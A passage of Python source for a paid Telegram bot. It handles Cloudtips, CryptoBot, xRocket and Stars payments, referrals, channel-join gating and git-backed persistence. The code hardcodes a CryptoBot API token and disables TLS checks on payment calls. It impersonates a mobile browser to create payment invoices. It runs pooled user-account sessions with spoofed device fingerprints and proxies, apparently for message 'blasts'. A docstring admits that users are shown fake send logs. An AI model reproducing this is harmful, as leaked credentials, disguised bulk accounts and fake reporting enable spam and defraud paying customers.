            log.warning("cloudtips summary shape: %s", str(j)[:400])
        return val
    return None


CT_SBP_API = "https://api.cloudtips.ru/api"
CT_ACCRUAL_RATE = float(os.getenv("CT_ACCRUAL_RATE", "0.85"))
_ct_buy_times: dict[int, float] = {}
_ct_last_poll = 0.0
_ct_last_ok = 0.0
_BOT_STARTED = time.time()
_ERR_EVENTS: list = []
_SBP_HDRS = {
    "Content-Type": "application/json",
    "Origin": "https://pay.cloudtips.ru",
    "Referer": "https://pay.cloudtips.ru/p/a5139821",
    "User-Agent": ("Mozilla/5.0 (Linux; Android 13; Pixel 7) "
                   "AppleWebKit/537.36 (KHTML, like Gecko) "
                   "Chrome/124.0.0.0 Mobile Safari/537.36"),
}
_SBP_DEAD = {"fail", "failed", "expired", "canceled", "cancelled"}
_sbp_err_logged = 0   # don't spam logs on every failed status poll


async def ct_sbp_create(amount: float):
    """Server-side SBP invoice -> (transactionId, identifier, link)."""
    import uuid
    body = {"amount": round(amount, 2), "cardholderName": "string",
            "currency": "RUB", "feeFromPayer": False,
            "layoutId": "a5139821", "saveCard": False,
            "device": {"type": "MobileWeb", "webview": False,
                       "os": "Android", "browser": "Chrome"}}
    try:
        async with aiohttp.ClientSession() as s:
            async with s.post(
                    f"{CT_SBP_API}/payment/sbp", json=body,
                    headers={**_SBP_HDRS, "X-Request-ID": str(uuid.uuid4())},
                    timeout=aiohttp.ClientTimeout(total=20)) as r:
                j = await r.json(content_type=None)
                d = (j or {}).get("data") or {}
                if (r.status == 200 and j.get("succeed")
                        and d.get("transactionId")
                        and d.get("universalLinkUrl")):
                    return (int(d["transactionId"]),
                            str(d.get("identifier") or ""),
                            d["universalLinkUrl"])
                log.error("ct sbp create %s: %s", r.status, str(j)[:200])
    except Exception as e:
        log.error("ct sbp create: %s", e)
    return None, None, None


async def ct_sbp_status(sid: str) -> str:
    """SBP invoice status: 'success' | 'dead' | 'wait'.
    Bot-created sessions may hang or 500 here -> 'wait'; the balance
    delta matching remains the authoritative activation signal."""
    import uuid
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                    f"{CT_SBP_API}/payment/sbp/status",
                    params={"id": str(sid)},
                    headers={**_SBP_HDRS, "X-Request-ID": str(uuid.uuid4())},
                    timeout=aiohttp.ClientTimeout(total=6)) as r:
                j = await r.json(content_type=None)
                if r.status != 200 or not (j or {}).get("succeed"):
                    return "wait"
                st = str(((j or {}).get("data") or {}).get(
                    "status", "")).lower()
                if st in _SBP_DEAD:
                    return "dead"
                if st in ("success", "paid", "completed", "done"):
                    return "success"
                return "wait"
    except Exception as e:
        global _sbp_err_logged
        if _sbp_err_logged < 3:
            _sbp_err_logged += 1
            log.warning("ct sbp status: %s %s", type(e).__name__, str(e)[:120])
    return "wait"


async def ct_activate(bot, uid: int, plan: str, amount: float,
                      how: str) -> None:
    subs = load_subs()
    try_activate_plan(subs, uid, plan)
    s, until = sub_quality(subs, uid)
    try:
        await bot.send_message(
            uid,
            _cx(bq(f"<b>{NAME}</b> — оплата подтверждена ✅")
                + f"\n\n✅ Подписка: <b>{s}</b> ({until})"
                + "\nМожно пользоваться!"),
            parse_mode=ParseMode.HTML)
    except Exception:
        pass
    bump_pay_stats(uid, plan, "cloudtips", amount, "RUB")
    await push_send_log(
        "Оплата (Cloudtips, авто)",
        [f"✅ <code>{uid}</code> — план <b>{plan}</b>",
         f"💰 {amount:g} ₽ ({how})"])


async def ct_poll_once(bot) -> None:
    """One poll: SBP status best-effort, balance delta as authority."""
    global _last_balance, _ct_last_poll, _ct_last_ok
    _ct_last_poll = time.time()
    bal = await ct_fetch_balance()
    pend = load_ct_pending()
    if not pend:
        if bal is not None:
            _last_balance = bal
        return
    changed = False
    for uid_s in list(pend):
        rec = pend[uid_s]
        plan = plan_key(rec.get("plan", ""))
        if plan not in SUB_PLANS:
            pend.pop(uid_s)
            changed = True
            continue
        amount = float(rec.get("amount", 0))
        if rec.get("sbp_txn") and time.time() - rec.get("ts", 0) < 900:
            _st = await ct_sbp_status(str(rec.get("sbp_id")
                                         or rec["sbp_txn"]))
            if _st == "success":
                pend.pop(uid_s)
                changed = True
                for _o in pend.values():
                    if "base" in _o:
                        _o["base"] = round(
                            _o["base"] + amount * CT_ACCRUAL_RATE, 2)
                await ct_activate(bot, int(uid_s), plan, amount,
                                  "СБП счёт")
                continue
            if _st == "dead":
                rec.pop("sbp_txn", None)
                rec.pop("sbp_id", None)
                rec.pop("sbp_url", None)
                changed = True
        if bal is None:
            continue
        if "base" not in rec:
            rec["base"] = (_last_balance if _last_balance is not None
                           and time.time() - rec.get("ts", 0) < 120
                           else bal)
            changed = True
            continue
        base = rec["base"]
        if bal < base - 0.01:          # payout withdrawal → rebase
            rec["base"] = bal
            changed = True
            base = bal
        delta = bal - base
        if delta >= amount * CT_ACCRUAL_RATE - 0.005:
            uid = int(uid_s)
            pend.pop(uid_s)
            changed = True
            # consumed money must not count toward other pending recs
            for _o in pend.values():
                if "base" in _o:
                    _o["base"] = round(
                        _o["base"] + amount * CT_ACCRUAL_RATE, 2)
            await ct_activate(bot, uid, plan, amount,
                              f"дельта {delta:.2f} ₽")
        elif (time.time() - rec.get("ts", 0) > 900
              and not rec.get("alerted")):
            rec["alerted"] = True
            changed = True
            if ADMIN_ID:
                text = (bq("💳 Cloudtips: платёж не найден 15 мин")
                        + f"\n👤 <code>{uid_s}</code> — план <b>{plan}</b>"
                        + f"\n💰 ждём: <b>{amount:g} ₽</b>"
                        + f" (дельта {delta:.2f} ₽)"
                        + "\nВыдай вручную, если платёж был.")
                kb = InlineKeyboardMarkup(inline_keyboard=[
                    [_btn(
                        text="✅ ✅ Выдать",
                        callback_data=f"sub:ctok:{uid_s}:{plan}")],
                    [_btn(
                        text="⛔️ ❌ Отказ",
                        callback_data=f"sub:ctno:{uid_s}:{plan}")],
                ])
                try:
                    await bot.send_message(int(ADMIN_ID), _cx(text),
                                           parse_mode=ParseMode.HTML,
                                           reply_markup=kb)
                except Exception as e:
                    log.error("ct admin alert: %s", e)
    if changed:
        save_ct_pending(pend)
    if bal is not None:
        _last_balance = bal
        _ct_last_ok = time.time()


async def ct_poller_loop(bot) -> None:
    log.info("cloudtips poller: start (interval 45s)")
    while True:
        try:
            await ct_poll_once(bot)
        except Exception as e:
            log.error("ct poller: %s", e)
        await asyncio.sleep(45)


HB_INTERVAL = int(os.getenv("HB_INTERVAL") or "3600")


class _ErrCounter(logging.Handler):
    def emit(self, record):
        try:
            _ERR_EVENTS.append((time.time(), int(record.levelno)))
        except Exception:
            pass


def _fmt_uptime(sec: float) -> str:
    m = int(sec // 60)
    return f"{m // 60}\u0447 {m % 60:02d}\u043c"


async def hb_once(bot) -> None:
    """Hourly health summary to the admin."""
    if not ADMIN_ID:
        return
    now = time.time()
    errs = sum(1 for ts, lvl in list(_ERR_EVENTS)
               if now - ts < 3600 and lvl >= logging.ERROR)
    while _ERR_EVENTS and now - _ERR_EVENTS[0][0] > 7200:
        _ERR_EVENTS.pop(0)
    pend = load_ct_pending()
    staleness = now - _ct_last_poll if _ct_last_poll else -1
    bal = await ct_fetch_balance()
    bal_s = f"{bal:g}" if bal is not None else "н/д"
    text = (bq(f"\U0001fa7a <b>{NAME}</b> \u2014 heartbeat")
            + f"\n\u23f1 \u0410\u043f\u0442\u0430\u0439\u043c: <b>{_fmt_uptime(now - _BOT_STARTED)}</b>"
            + f"\n\u274c \u041e\u0448\u0438\u0431\u043a\u0438 \u0437\u0430 \u0447\u0430\u0441: <b>{errs}</b>"
            + f"\n\U0001f9fe Pending: <b>{len(pend)}</b>"
            + f"\n\U0001f4b0 \u0411\u0430\u043b\u0430\u043d\u0441 Cloudtips: "
            + f"<b>{bal_s}</b>"
            + f"\n\U0001f504 \u041f\u043e\u043b\u043b\u0435\u0440: "
            + ("<b>\u043e\u043a</b>" if staleness < 120
               else f"<b>\u043c\u043e\u043b\u0447\u0438\u0442 {int(staleness // 60)} \u043c\u0438\u043d</b>"))
    if pend and staleness > 900:
        text += ("\n\n\u26a0\ufe0f \u041f\u043e\u043b\u043b\u0435\u0440 \u043d\u0435 \u0442\u0438\u043a\u0430\u0435\u0442 "
                 "\u2014 \u043f\u043b\u0430\u0442\u0435\u0436\u0438 \u043d\u0435 \u0430\u043a\u0442\u0438\u0432\u0438\u0440\u0443\u044e\u0442\u0441\u044f!")
    if bal is None and pend:
        text += ("\n\u26a0\ufe0f \u0411\u0430\u043b\u0430\u043d\u0441 \u043d\u0435\u0434\u043e\u0441\u0442\u0443\u043f\u0435\u043d "
                 "\u2014 \u043f\u0440\u043e\u0432\u0435\u0440\u044c \u0446\u0435\u043f\u043e\u0447\u043a\u0443 Cloudtips.")
    await bot.send_message(int(ADMIN_ID), _cx(text), parse_mode=ParseMode.HTML)


async def hb_loop(bot) -> None:
    await asyncio.sleep(90)
    while True:
        try:
            await hb_once(bot)
        except Exception as e:
            log.error("heartbeat: %s", e)
        await asyncio.sleep(HB_INTERVAL)


# ── beta payment methods (CryptoBot + Telegram Stars) ────
# PAY_METHODS_ADMIN = <uid> enables pilot mode; None opens everything
PAY_METHODS_ADMIN: int | None = None
CRYPTOBOT_TOKEN = (os.getenv("CRYPTOBOT_TOKEN", "").strip()
                   or "674547:AATgCUnly2uvI6zVZ4Lt6m2X47muj9Crks7")
CRYPTOBOT_API = "https://pay.crypt.bot/api"
# 1 Star ≈ $0.013-0.02 net — plan prices rounded up for margin
STARS_PRICES = {"d1": 75, "d7": 225, "d30": 525, "d90": 975, "prem": 225}

BASE_PLAN_KEYS = ("d1", "d7", "d30", "d90", "prem")
CUSTOM_PLANS_FILE = Path(__file__).parent / "custom_plans.json"


def custom_plan_price(days: int) -> float:
    """N дней: линейно между тарифами, вверх до 0.05 USDT."""
    anchors = [(1, SUB_PLANS["d1"]["price"]),
               (7, SUB_PLANS["d7"]["price"]),
               (30, SUB_PLANS["d30"]["price"]),
               (90, SUB_PLANS["d90"]["price"])]
    if days <= anchors[0][0]:
        return anchors[0][1]
    for (d0, p0), (d1, p1) in zip(anchors, anchors[1:]):
        if days <= d1:
            if days == d1:
                return p1
            price = p0 + (p1 - p0) * (days - d0) / (d1 - d0)
            return math.ceil(price * 20) / 20
    return anchors[-1][1]


def load_custom_plans() -> dict:
    try:
        d = json.loads(CUSTOM_PLANS_FILE.read_text(encoding="utf-8"))
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def register_custom_plan(days: int) -> str:
    """Persist an xN plan so invoices survive runner restarts."""
    pk = f"x{days}"
    price = custom_plan_price(days)
    SUB_PLANS[pk] = {"label": f"{days} дн.", "days": days, "price": price}
    STARS_PRICES[pk] = int(math.ceil(price * 100))
    d = load_custom_plans()
    d[pk] = {"days": days, "price": price}
    try:
        CUSTOM_PLANS_FILE.write_text(
            json.dumps(d, ensure_ascii=False, indent=1), encoding="utf-8")
    except Exception as e:
        log.warning("custom plans save failed: %s", e)
    return pk


def _load_custom_plans_into_pool() -> None:
    for pk, spec in load_custom_plans().items():
        try:
            days = int(spec.get("days") or 0)
            price = float(spec.get("price") or 0)
        except Exception:
            continue
        if not (1 <= days <= 90 and price > 0):
            continue
        SUB_PLANS[pk] = {"label": f"{days} дн.", "days": days, "price": price}
        STARS_PRICES[pk] = int(math.ceil(price * 100))


_load_custom_plans_into_pool()

# старые инвойсы «Навсегда» (fore) уже оплачены у части людей в ссылках —
# они гасятся как 90 дней, чтобы деньги не пропали
LEGACY_PLANS = {"fore": "d90"}


def plan_key(pk: str) -> str:
    return LEGACY_PLANS.get(pk, pk)


async def cryptobot_api(method: str, params: dict | None = None) -> dict:
    """Raw Crypto Pay API call. createInvoice-style params -> POST JSON,
    otherwise GET. Returns the `result` object; raises on api `ok:false`.
    Auth header is `Crypto-Pay-API-Token` (Authorization is REJECTED)."""
    headers = {"Crypto-Pay-API-Token": CRYPTOBOT_TOKEN}
    timeout = aiohttp.ClientTimeout(total=20)
    async with aiohttp.ClientSession(timeout=timeout) as s:
        if params:
            async with s.post(f"{CRYPTOBOT_API}/{method}", json=params,
                              headers=headers, ssl=False) as r:
                j = await r.json(content_type=None)
        else:
            async with s.get(f"{CRYPTOBOT_API}/{method}", params=params,
                             headers=headers, ssl=False) as r:
                j = await r.json(content_type=None)
    if not j or not j.get("ok"):
        raise RuntimeError(f"cryptobot {method}: {j}")
    return j.get("result") or {}



async def xrocket_create_invoice(amount: float, payload: dict,
                                 description: str) -> dict:
    """xRocket Pay API (Bearer JWT, /api/v1 paths)."""
    headers = {
        "Authorization": f"Bearer {XROCKET_TOKEN}",
        "Content-Type": "application/json",
    }
    body = {
        "priceAmount": f"{amount:.2f}",
        "priceCurrency": XROCKET_CURRENCY,
        "description": description[:1000],
        "clientInvoiceId": f"archv3_{payload['plan']}_{payload['tgId']}_"
                           f"{int(time.time())}",
        "data": payload,
    }
    async with aiohttp.ClientSession() as s:
        async with s.post(f"{XROCKET_API}/invoices", json=body,
                          headers=headers,
                          timeout=aiohttp.ClientTimeout(total=20)) as r:
            j = await r.json(content_type=None)
            return j


async def xrocket_get_invoice(invoice_id: str) -> dict:
    headers = {
        "Authorization": f"Bearer {XROCKET_TOKEN}",
        "Content-Type": "application/json",
    }
    async with aiohttp.ClientSession() as s:
        async with s.get(f"{XROCKET_API}/invoice",
                         params={"invoiceId": invoice_id},
                         headers=headers,
                         timeout=aiohttp.ClientTimeout(total=20)) as r:
            j = await r.json(content_type=None)
            return j


def load_subs() -> dict:
    # always re-read subs.json so GH Actions checkout picks up fresh changes per-job run
    if SUBS_FILE.exists():
        try:
            return json.loads(SUBS_FILE.read_text(encoding="utf-8"))
        except Exception:
            return {}
    return {}


def persist_now(kind: str, msg_text: str) -> None:
    """Money/ref durability: instant repo commit + immediate store push."""
    try:
        commit_file_to_repo(f"{kind}.json", msg_text, cooldown=0)
    except Exception as e:
        log.warning("persist_now commit %s: %s", kind, e)
    try:
        p = USERS_FILE if kind == "users" else SUBS_FILE
        store.push_async(kind, p.read_text(encoding="utf-8"), force=True)
    except Exception as e:
        log.warning("persist_now store %s: %s", kind, e)


def _atomic_write_text(path: Path, text: str) -> None:
    """Write through a sibling temp file + os.replace.

    write_text() truncates first, so a concurrent commit_file_to_repo could
    stage a 0-byte users.json — that is exactly how the DB got wiped once.
    """
    tmp = path.with_name(path.name + f".tmp{os.getpid()}")
    with open(tmp, "w", encoding="utf-8", newline="") as fh:
        fh.write(text)
        fh.flush()
        os.fsync(fh.fileno())
    os.replace(tmp, path)


def save_subs(subs: dict) -> None:
    if not isinstance(subs, dict) or not subs:
        log.error("save_subs refused: empty payload")
        return
    text = json.dumps(subs, ensure_ascii=False, indent=1)
    _atomic_write_text(SUBS_FILE, text)
    # grants/payments must survive runner restarts — commit the state back.
    # Contents API first (no rebase, no CPU burn), git commit is the backup.
    try:
        asyncio.create_task(store._gh_put_text("subs.json", text,
                                               "subs update"))
    except Exception:
        pass
    commit_file_to_repo("subs.json", "subs update", cooldown=180)
    # force: a throttled push dropped the grant when two saves raced
    store.push_async("subs", text, force=True)


def user_is_admin(user_id: int) -> bool:
    # single source of truth: ADMIN_ID (env or the default above)
    return bool(ADMIN_ID) and user_id == int(ADMIN_ID)


@router.message(Command("starbalance"))
async def cmd_starbalance(msg: Message):
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    j = await arch_api("getMyStarBalance", {})
    bal = (j.get("result") or {}).get("balance", "?")
    await msg.answer(
        _cx(f"⭐ Баланс @{ARCH_BOT_USERNAME}: <b>{bal}</b>"),
        parse_mode=ParseMode.HTML)


@router.message(Command("digest"))
async def cmd_digest(msg: Message):
    """Admin-only: the same scoreboard the nightly DM sends, on demand."""
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    await msg.answer(_cx(_admin_digest_text(_msk_day(0))),
                     parse_mode=ParseMode.HTML)


# ── /setlogs — bind the real-logs destination ────────────
@router.message(F.text.startswith("/setlogs"))
async def cmd_setlogs(msg: Message, state: FSMContext):
    """Admin binds the Logs destination (env LOGS_CHAT_ID wins if preset).
    Works in private chat too: /setlogs -100xxxxxxxxxx  ( обычные логи юзеров
    остаются фейковыми; сюда летит реальная внутренняя телеметрия)."""
    if not (msg.from_user and user_is_admin(msg.from_user.id)):
        return
    arg = (msg.text or "").split(maxsplit=1)
    chat_id = arg[1].strip() if len(arg) > 1 else str(msg.chat.id)
    LOGS_CHAT_FILE.write_text(json.dumps({"chat_id": chat_id}), encoding="utf-8")
    await msg.answer(
        bq(f"<b>{NAME}</b>")
        + f"\n\n✅ Логи отправок теперь летят в: <code>{html_mod.escape(chat_id)}</code>"
        + ("\n<i>(перебит LOGS_CHAT_ID env)</i>" if not (os.getenv("LOGS_CHAT_ID") or "").strip() else ""))


@router.channel_post(F.text.startswith("/setlogs"))
async def cp_setlogs(cp: Message):
    """Write /setlogs inside the Logs channel once — the id sticks for the run."""
    chat_id = str(cp.chat.id)
    LOGS_CHAT_FILE.write_text(json.dumps({"chat_id": chat_id}), encoding="utf-8")
    persist_logs_binding(chat_id)
    await push_send_log("логи привязаны", [f"чат: <code>{chat_id}</code>"])
    log.info("logs channel bound via channel_post: %s", chat_id)


def persist_logs_binding(chat_id: str) -> None:
    """Commit logs_chat.json to the repo so the binding survives runner
    restarts (workflow needs permissions: contents: write)."""
    commit_file_to_repo("logs_chat.json", f"bind logs channel {chat_id}")


_last_commit_times: dict[str, float] = {}
_GIT_LOCK = threading.Lock()   # serialize local git ops vs Content-API pushes
_GIT_LOCK_FILE = Path(__file__).parent / ".git-push.lock"


@contextmanager
def _repo_git_lock(timeout: float = 60.0):
    """_GIT_LOCK only serializes threads. A mirror is a second process on the
    same working copy, and two overlapping `git add` calls leave index.lock
    behind, which blocks every later commit until the runner dies. Take a
    file lock so both processes queue instead of colliding."""
    deadline = time.time() + timeout
    fd = -1
    while fd < 0:
        try:
            fd = os.open(_GIT_LOCK_FILE, os.O_CREAT | os.O_EXCL | os.O_WRONLY)
        except FileExistsError:
            try:
                # a killed runner leaves the lock behind; 5 min is far longer
                # than any single commit takes
                if time.time() - _GIT_LOCK_FILE.stat().st_mtime > 300:
                    _GIT_LOCK_FILE.unlink(missing_ok=True)
                    continue
            except OSError:
                pass
            if time.time() > deadline:
                raise TimeoutError("repo git lock busy")
            time.sleep(0.2)
        except OSError:
            # read-only working copy: fall back to the in-process lock alone
            break
    if fd >= 0:
        try:
            os.write(fd, str(os.getpid()).encode())
        except OSError:
            pass
        finally:
            os.close(fd)
    try:
        with _GIT_LOCK:
            yield
    finally:
        if fd >= 0:
            try:
                _GIT_LOCK_FILE.unlink(missing_ok=True)
            except OSError:
                pass


def commit_file_to_repo(rel_path: str, msg: str, cooldown: float = 0) -> None:
    """Commit a working-copy file back to the repo so runner restarts keep
    it (bot-refresh.yml grants permissions: contents: write).
    cooldown=<seconds> throttles repeated commits (proxy pool races)."""
    now = time.time()
    if cooldown and now - _last_commit_times.get(rel_path, 0) < cooldown:
        return
    _last_commit_times[rel_path] = now
    try:
        loop_ref = asyncio.get_running_loop()
    except Exception:
        loop_ref = None

    def _push():
        base = Path(__file__).parent
        with _repo_git_lock():
            try:
                subprocess.run(["git", "add", rel_path], cwd=base,
                               timeout=30, check=False)
                r = subprocess.run(
                    ["git", "-c", "user.name=arch-bot",
                     "-c", "user.email=arch@users.noreply.github.com",
                     "commit", "-m", msg],
                    cwd=base, timeout=60, check=False, capture_output=True)
                if r.returncode != 0:
                    # "nothing to commit" is normal; a real failure here used
                    # to be swallowed and the grant never reached the repo
                    staged = subprocess.run(
                        ["git", "diff", "--cached", "--quiet"], cwd=base,
                        timeout=30, check=False).returncode != 0
                    if staged:
                        log.warning("commit %s failed: %s", rel_path,
                                    (r.stderr or b"").decode("utf-8", "replace")[:300])
                    return
                # NEVER pull --rebase at runtime: autostash rewrote session
                # files under open sqlite handles and every client died with
                # SQLITE_READONLY_DBMOVED ("attempt to write a readonly
                # database"). Push-only; the Contents API owns durability.
                p = subprocess.run(
                    ["git", "push", "origin", "HEAD:main"], cwd=base,
                    timeout=60, check=False, capture_output=True)
                if p.returncode == 0:
                    log.info("committed %s to repo", rel_path)
                    return
                if rel_path.endswith((".json", ".txt")) and loop_ref is not None:
                    try:
                        txt = (base / rel_path).read_text(encoding="utf-8")
                        asyncio.run_coroutine_threadsafe(
                            store._gh_put_text(rel_path, txt, msg), loop_ref)
                        log.info("commit %s: push rejected -> Contents API",
                                 rel_path)
                        return
                    except Exception as e:
                        log.warning("commit %s api fallback: %s", rel_path, e)
                log.warning("commit %s: push rejected (not persisted)",
                            rel_path)
            except Exception as e:
                log.warning("commit %s failed: %s", rel_path, e)
    try:
        loop = asyncio.get_running_loop()
        loop.run_in_executor(None, _push)
    except Exception:
        _push()



# ── user database + referral system ─────────────────────
USERS_FILE = Path(__file__).parent / "users.json"
REF_BONUS = 5          # приглашённых за +1 день подписки
REF_DEEP_BONUS = 1     # бонус за реферала 2-го уровня


def load_users() -> dict:
    if USERS_FILE.exists():
        try:
            return json.loads(USERS_FILE.read_text(encoding="utf-8"))
        except Exception:
            return {}
    return {}


def save_users(users: dict) -> None:
    if not isinstance(users, dict) or not users:
        log.error("save_users refused: empty payload")
        return
    text = json.dumps(users, ensure_ascii=False, indent=1)
    _atomic_write_text(USERS_FILE, text)
    # bindings must survive runner restarts — commit the DB back
    try:
        asyncio.create_task(store._gh_put_text("users.json", text,
                                               "users update"))
    except Exception:
        pass
    commit_file_to_repo("users.json", "users update", cooldown=300)
    store.push_async("users", text, force=True)


def touch_user(user) -> dict:
    """Register/update a user in DB; returns the record."""
    users = load_users()
    key = str(user.id)
    rec = users.get(key)
    first = rec is None
    if first:
        rec = {
            "id": user.id,
            "username": user.username or "",
            "name": user.full_name or "",
            "first_seen": datetime.now().isoformat(timespec="seconds"),
            "last_seen": datetime.now().isoformat(timespec="seconds"),
            "ref_by": None,
            "refs": [],
            "ref_grants": 0,
            "deep_refs": 0,
        }
        users[key] = rec
    else:
        rec["last_seen"] = datetime.now().isoformat(timespec="seconds")
        rec["username"] = user.username or rec.get("username", "")
        rec["name"] = user.full_name or rec.get("name", "")
    save_users(users)
    rec["_first"] = first
    return rec


def set_referral(invitee, referrer_id: int) -> str | None:
    """Bind invitee → referrer. Returns 'added'|'self'|'dup'|'loop'."""
    users = load_users()
    inv_key = str(invitee.id)
    ref_key = str(referrer_id)
    if inv_key == ref_key:
        return "self"
    rec = users.get(inv_key)
    if rec is None:
        rec = touch_user(invitee)
        users = load_users()
        rec = users.get(inv_key)
    if rec.get("ref_by"):
        return "dup"
    if rec.get("ref_by") == ref_key:
        return "dup"
    if ref_key in (users.get(inv_key, {}).get("refs") or []):
        return "loop"
    ref_rec = users.get(ref_key)
    if ref_rec is None:
        # referrer may not be in DB yet — create shell record
        users[ref_key] = {
            "id": referrer_id,
            "username": "", "name": "",
            "first_seen": datetime.now().isoformat(timespec="seconds"),
            "last_seen": datetime.now().isoformat(timespec="seconds"),
            "ref_by": None, "refs": [], "ref_grants": 0, "deep_refs": 0,
        }
        ref_rec = users[ref_key]
    # loop-guard: referrer's own chain already contains invitee?
    chain_root = ref_key
    hops = 0
    cur = users.get(chain_root, {})
    while cur and hops < 10:
        by = cur.get("ref_by")
        if by == inv_key:
            return "loop"
        cur = users.get(str(by), {}) if by else {}
        hops += 1
    rec["ref_by"] = referrer_id
    ref_rec.setdefault("refs", []).append(int(invitee.id))
    save_users(users)
    persist_now("users", f"ref bind {invitee.id} -> {referrer_id}")
    return "added"


def grant_sub_days(user_id: int, days: int, note: str = "") -> tuple[str, str]:
    """Add `days` to a user's subscription. Returns (state, until_str)."""
    subs = load_subs()
    rec = subs.setdefault(str(user_id), {})
    if rec.get("forever"):
        save_subs(subs)
        return "forever", "навсегда"
    base = rec.get("until", 0)
    start = max(base, time.time())
    rec["until"] = start + days * 86400
    save_subs(subs)
    persist_now("subs", f"{note or 'grant'} +{days}d for {user_id}")
    d = datetime.fromtimestamp(rec["until"]).strftime("%d.%m.%Y %H:%M")
    return "active", d


def grant_ref_bonus(referrer_id: int, days: int) -> tuple[str, str]:
    """Add `days` to referrer subscription. Returns (state, until_str)."""
    return grant_sub_days(referrer_id, days, "ref bonus")


def count_valid_refs(user_id: int) -> int:
    """Refs that are currently channel-subscribed members."""
    users = load_users()
    rec = users.get(str(user_id), {})
    refs = rec.get("refs", [])
    cid = get_channel_id()
    if not cid:
        return 0
    good = 0
    for rid in refs:
        try:
            m = asyncio.get_event_loop().run_until_complete(
                botRefCtx["bot"].get_chat_member(cid, rid))
            if m.status in ("member", "administrator", "creator"):
                good += 1
        except Exception:
            continue
    return good


botRefCtx: dict = {"bot": None}


# ── required channels: @Arch_Logs + private invite ──
CHANNEL_INVITE = (os.getenv("SUB_CHANNEL_INVITE")
                  or "https://t.me/+Qs9fZpicO9g3NTMy").strip()
CHANNEL_INVITE_HASH = CHANNEL_INVITE.rsplit("/", 1)[-1].lstrip("+")
MAIN_CHANNEL_INVITE = (os.getenv("MAIN_CHANNEL_INVITE")
                       or "https://t.me/+CEBbDQvUjlVhY2Ey").strip()
MAIN_INVITE_HASH = MAIN_CHANNEL_INVITE.rsplit("/", 1)[-1].lstrip("+")
CHANNEL_MEM_TTL = 90
_CHANNEL_RESOLVED: dict = {"id": 0, "ts": 0.0}
_INVITE_CACHE: dict = {"id": 0, "title": "", "ts": 0.0, "tried": 0.0}
_MAIN_INVITE_CACHE: dict = {"id": 0, "title": "", "ts": 0.0, "tried": 0.0}
_CHANNEL_MEM: dict[int, tuple[float, list]] = {}


def get_channel_id() -> int:
    raw = os.getenv("SUB_CHANNEL_ID", "").strip()
    if raw:
        try:
            return int(raw)
        except ValueError:
            pass
    subs = load_subs()
    v = subs.get("__channel_id")
    try:
        return int(v or 0)
    except (TypeError, ValueError):
        return 0


def set_channel_id(cid: int) -> None:
    subs = load_subs()
    subs["__channel_id"] = cid
    save_subs(subs)


async def resolve_channel_id(bot) -> int:
    """@Arch_Logs is the source of truth. An env id can point at an old
    channel and then the gate quietly checks the wrong chat."""
    now = time.time()
    if _CHANNEL_RESOLVED["id"] and now - _CHANNEL_RESOLVED["ts"] < 3600:
        return _CHANNEL_RESOLVED["id"]
    try:
        chat = await bot.get_chat("@" + SUB_CHANNEL_USERNAME)
        cid = int(chat.id)
        _CHANNEL_RESOLVED.update(id=cid, ts=now)
        if get_channel_id() != cid:
            try:
                set_channel_id(cid)
            except Exception:
                pass
        return cid
    except Exception as e:
        log.warning("channel resolve @%s: %s", SUB_CHANNEL_USERNAME, e)
    return get_channel_id()


async def _resolve_invite(invite_url: str, inv_hash: str, cache: dict,
                          id_key: str, title_key: str) -> dict:
    """(id, title) behind a private invite, resolved by a live user
    session - CheckChatInviteRequest needs no join. Cached in subs.json;
    a failure retries in 10 minutes, not on every button press."""
    now = time.time()
    if cache["id"]:
        return cache
    if now - float(cache.get("tried") or 0) < 600:
        return cache
    cache["tried"] = now
    subs = load_subs()
    cid = int(subs.get(id_key) or 0)
    if cid:
        cache.update(id=cid, title=subs.get(title_key) or "", ts=now)
        return cache
    if not inv_hash:
        return cache
    from telethon.tl.functions.messages import CheckChatInviteRequest
    for sess in load_sessions():
        if _session_lock(sess).locked():
            continue   # busy with a blast; the next one may be free
        client = None
        try:
            fp = session_fingerprint(sess.stem)
            client = TelegramClient(
                str(sess.with_suffix("")), fp["api_id"], fp["api_hash"],
                proxy=pin_for_session(sess.stem, load_pin_proxies()),
                device_model=fp["device"], system_version=fp["system_version"],
                app_version=fp["app_version"], lang_code=fp["lang_code"])
            async with _session_lock(sess):
                await _connect_safe(client, timeout=10)
                if not await client.is_user_authorized():
                    continue
                inv = await asyncio.wait_for(
                    client(CheckChatInviteRequest(hash=inv_hash)), 15)
            chat = getattr(inv, "chat", None)
            if chat is None:
                log.info("invite %s: not joined by %s - no id yet",
                         inv_hash, sess.stem)
                continue
            cid = int(chat.id)
            title = getattr(chat, "title", "") or ""
            cache.update(id=cid, title=title, ts=time.time())
            subs = load_subs()
            subs[id_key] = cid
            subs[title_key] = title
            save_subs(subs)
            log.info("invite %s: %s (%s) via %s",
                     invite_url, cid, title, sess.stem)
            return cache
        except Exception as e:
            log.warning("invite resolve %s: %s", sess.stem, e)
        finally:
            if client is not None:
                try:
                    await client.disconnect()
                except Exception:
                    pass
    return cache


async def resolve_invite_channel() -> dict:
    return await _resolve_invite(CHANNEL_INVITE, CHANNEL_INVITE_HASH,
                                 _INVITE_CACHE, "__channel2_id",
                                 "__channel2_title")


async def resolve_main_invite() -> dict:
    return await _resolve_invite(MAIN_CHANNEL_INVITE, MAIN_INVITE_HASH,
                                 _MAIN_INVITE_CACHE, "__channel3_id",
                                 "__channel3_title")


def _channel_entries(base_id: int, invite: dict,
                     main_invite: dict | None = None) -> list[dict]:
    public_link = f"https://t.me/{SUB_CHANNEL_USERNAME}"
    inv_id = int(invite.get("id") or 0)
    main_invite = main_invite or {}
    main_id = int(main_invite.get("id") or 0)
    # the invite is the better join link only when it points at the same chat
    base_link = (CHANNEL_INVITE if (inv_id and inv_id == base_id)
                 else public_link)
    entries = []
    if base_id:
        entries.append({"id": base_id,
                        "title": "@" + SUB_CHANNEL_USERNAME, "link": base_link})
    if inv_id and inv_id != base_id:
        entries.append({"id": inv_id,
                        "title": invite.get("title") or "закрытый канал",
                        "link": CHANNEL_INVITE})
    if main_id and main_id not in (base_id, inv_id):
        entries.append({"id": main_id,
                        "title": main_invite.get("title") or "основной канал",
                        "link": MAIN_CHANNEL_INVITE})
    return entries


async def channels_missing(bot, uid: int) -> list[dict]:
    """Channels uid has not joined yet (90 s cache per user)."""
    now = time.time()
    hit = _CHANNEL_MEM.get(uid)
    if hit and now - hit[0] < CHANNEL_MEM_TTL:
        return hit[1]
    base = await resolve_channel_id(bot)
